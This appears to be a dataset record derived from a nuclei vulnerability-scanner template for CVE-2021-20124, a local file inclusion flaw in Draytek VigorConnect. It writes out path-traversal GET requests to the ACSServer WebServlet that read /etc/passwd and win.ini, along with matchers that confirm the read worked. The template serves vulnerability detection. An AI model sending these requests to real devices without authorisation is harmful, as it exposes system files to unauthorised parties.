# Slot: 807ea565fedff4bf
## Domain
security/nuclei/high

## Invariant
Draytek VigorConnect 6.0-B3 - Local File Inclusion

## Context
tags: cve2021, cve, draytek, lfi, vigorconnect, tenable, kev, vkev, vuln
cwe: CWE-22
provenance: nuclei-templates/http/cves/2021/CVE-2021-20124.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/ACSServer/WebServlet?act=getMapImg_acs2&filename=../../../../../../../etc/passwd', '{{BaseURL}}/ACSServer/WebServlet?act=getMapImg_acs2&filename=../../../../../../../windows/win.ini']

## Gate
- word part=header values=['application/octet-stream'] cond=or
- regex part=body values=['root:.*:0:0:', 'for 16-bit app support'] cond=or
- status part=body values=[200] cond=or

## Embedding
8O34BBPt+gjz8RHwDO0F/gUL/v8KABHv+QIJ+wnCCvz3BA8C7gDr/v8E9Pz0/wP1DQcU9QcQ/voLBfIHCBjGCgoBBvP3+/4RCSUR9Qr4/fv6APzy/QD6GgkH/vsO9fD7Ifn5f+QE7wETBvfxE/sWBgb3Cu/sCgIKAwIb+g8G/xoEFe0LA/kC//z8AwH/BPPqAQ/lCAP0/gXlF/wMEvrmEAz79STy1Q0PAPMB/QsE9AD4E/wO+gTvEvzzAwX2At70/Q4I//oEAPAiCQkd5/7t4vru9woOA94D4xEP+woJ/ZIN8Pfx5woF9/IODADuBf8l6/YH9uviBgf8LvoP7xEZBecfAQIaCAz6CQLmE+77Cgr68hgGFCz76QQJCAUKAfgGAw34KP0KHf32CBH0BPv7DPr1BOoFBA4ZC/f4/f4d/50QCAX0DRHm4v78//P0/hgdAhDsAAU8AukG7Q0EAgEBAAMLBgP7B+zvB/L6+eL89gTqBPnx9wUGE+D/BAryEBDz

## Metadata
- source: marked
- severity: high
